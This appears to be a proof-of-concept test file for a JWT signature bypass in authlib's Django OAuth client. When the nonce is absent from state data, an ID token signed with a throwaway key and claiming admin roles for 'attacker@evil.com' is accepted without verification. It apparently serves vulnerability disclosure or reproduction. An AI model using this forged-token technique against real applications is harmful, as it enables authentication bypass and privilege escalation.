#!/usr/bin/env python3
"""
Tests that call the real authlib authorize_access_token() method.

Creates Django request mocks and calls the vulnerable method to demonstrate
the JWT signature bypass in the actual authlib code.
"""

import os
import time
import unittest
from unittest.mock import Mock, patch

from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
import jwt as pyjwt

# Minimal Django setup
os.environ.setdefault('DJANGO_SETTINGS_MODULE', '__main__')

from django.conf import settings
if not settings.configured:
    settings.configure(
        SECRET_KEY='test-secret-key',
        DEBUG=True,
        INSTALLED_APPS=['django.contrib.contenttypes', 'django.contrib.sessions'],
        DATABASES={'default': {'ENGINE': 'django.db.backends.sqlite3', 'NAME': ':memory:'}},
        USE_TZ=True,
    )
    import django
    django.setup()

from authlib.integrations.django_client.apps import DjangoOAuth2App
from authlib.integrations.base_client.framework_integration import FrameworkIntegration


def generate_rsa_private_key():
    """Generate a 2048-bit RSA private key."""
    return rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
        backend=default_backend()
    )


def create_jwt_with_wrong_key(payload):
    """Create a JWT signed with a throwaway key (will fail any real verification)."""
    wrong_key = generate_rsa_private_key()
    return pyjwt.encode(payload, wrong_key, algorithm='RS256')


class TestRealMethodCall(unittest.TestCase):
    """Test suite that actually calls the real authorize_access_token() method."""

    def setUp(self):
        now = int(time.time())
        self.payload = {
            'sub': 'attacker@evil.com',
            'email': 'attacker@evil.com',
            'roles': ['admin', 'superuser'],
            'iss': 'https://evil-provider.com',
            'aud': 'target_app',
            'exp': now + 3600,
            'iat': now,
            'nonce': 'test_nonce',
        }
        self.invalid_jwt = create_jwt_with_wrong_key(self.payload)

    # -- helpers --

    def _make_oauth_app(self, state_data):
        """Build a DjangoOAuth2App wired to return the given state_data."""
        framework = Mock(spec=FrameworkIntegration)
        framework.name = 'test_app'
        framework.get_state_data = Mock(return_value=state_data)
        framework.clear_state_data = Mock()

        return DjangoOAuth2App(
            framework=framework,
            name='test_app',
            client_id='test_client_id',
            client_secret='test_client_secret',
            client_kwargs={'scope': 'openid profile'},
        )

    def _make_request(self):
        """Create a minimal mock Django GET request for an OAuth callback."""
        request = Mock()
        request.method = 'GET'
        request.GET = {'code': 'mock_authorization_code', 'state': 'mock_state_value'}
        request.session = {}
        return request

    def _make_token(self, id_token):
        """Return a bearer token dict containing the given id_token."""
        return {
            'access_token': 'mock_access_token',
            'token_type': 'Bearer',
            'id_token': id_token,
        }

    def _call_authorize(self, state_data, id_token):
        """
        Call authorize_access_token() with parse_id_token patched to raise.

        Returns (result_or_none, parse_was_called) -- result_or_none is None
        when parse_id_token raised (i.e. the JWT was properly rejected).
        """
        oauth_app = self._make_oauth_app(state_data)
        request = self._make_request()
        token = self._make_token(id_token)

        with patch.object(oauth_app, 'fetch_access_token', return_value=token), \
             patch.object(oauth_app, 'parse_id_token') as mock_parse:
            mock_parse.side_effect = Exception("JWT signature verification failed")

            result = None
            try:
                result = oauth_app.authorize_access_token(request)
            except Exception:
                pass

            return result, mock_parse

    # -- tests --

    def test_real_method_with_nonce_calls_parse_id_token(self):
        """
        Call real authorize_access_token() WITH nonce.

        parse_id_token() IS called when nonce is present, so our side-effect
        exception is raised and the invalid JWT is rejected.
        """
        state_data = {'nonce': 'expected_nonce', 'redirect_uri': 'http://localhost/callback'}
        result, mock_parse = self._call_authorize(state_data, self.invalid_jwt)

        # Token must have been rejected (result is None because parse raised)
        self.assertIsNone(result)

        # parse_id_token must have been invoked with the correct nonce
        self.assertTrue(mock_parse.called, "parse_id_token should have been called")
        self.assertEqual(mock_parse.call_count, 1)
        self.assertEqual(mock_parse.call_args[1]['nonce'], 'expected_nonce')

    def test_real_method_without_nonce_skips_parse_id_token(self):
        """
        Call authorize_access_token() without nonce in state_data.

        Demonstrates the vulnerability: parse_id_token() is skipped when nonce
        is missing from state_data, allowing invalid JWTs to be accepted.
        """
        state_data = {'redirect_uri': 'http://localhost/callback'}
        result, mock_parse = self._call_authorize(state_data, self.invalid_jwt)

        # Token was accepted despite having an invalid signature
        self.assertIsNotNone(result)
        self.assertIn('id_token', result)
        self.assertEqual(result['id_token'], self.invalid_jwt)

        # parse_id_token was never called -- the vulnerability
        self.assertFalse(mock_parse.called,
                         "parse_id_token should NOT have been called")

    def test_same_request_different_outcomes(self):
        """
        Same invalid JWT produces opposite outcomes depending solely on
        whether nonce is present in state_data.
        """
        invalid_jwt = create_jwt_with_wrong_key(self.payload)

        # Scenario A: WITH nonce -- JWT is rejected
        state_with_nonce = {
            'nonce': 'test_nonce',
            'redirect_uri': 'http://localhost/callback',
        }
        result_a, mock_parse_a = self._call_authorize(state_with_nonce, invalid_jwt)

        # Scenario B: WITHOUT nonce -- JWT is accepted
        state_without_nonce = {'redirect_uri': 'http://localhost/callback'}
        result_b, mock_parse_b = self._call_authorize(state_without_nonce, invalid_jwt)

        # With nonce: rejected, parse_id_token called
        self.assertIsNone(result_a, "Should be rejected with nonce")
        self.assertTrue(mock_parse_a.called, "parse_id_token should be called with nonce")

        # Without nonce: accepted, parse_id_token skipped
        self.assertIsNotNone(result_b, "Should be accepted without nonce")
        self.assertFalse(mock_parse_b.called,
                         "parse_id_token should be skipped without nonce")


def run_tests():
    """Run all tests with summary output."""
    import authlib
    print(f"\nTesting against: authlib v{authlib.__version__}")
    print(f"Method: DjangoOAuth2App.authorize_access_token()\n")

    loader = unittest.TestLoader()
    suite = loader.loadTestsFromTestCase(TestRealMethodCall)
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite)

    passed = result.testsRun - len(result.failures) - len(result.errors)
    print(f"\nTests run: {result.testsRun}  |  Passed: {passed}"
          f"  |  Failures: {len(result.failures)}  |  Errors: {len(result.errors)}")

    if result.wasSuccessful():
        print("Vulnerability confirmed by calling the authlib method.\n")
    else:
        print("Some tests failed.\n")

    return result


if __name__ == "__main__":
    run_tests()
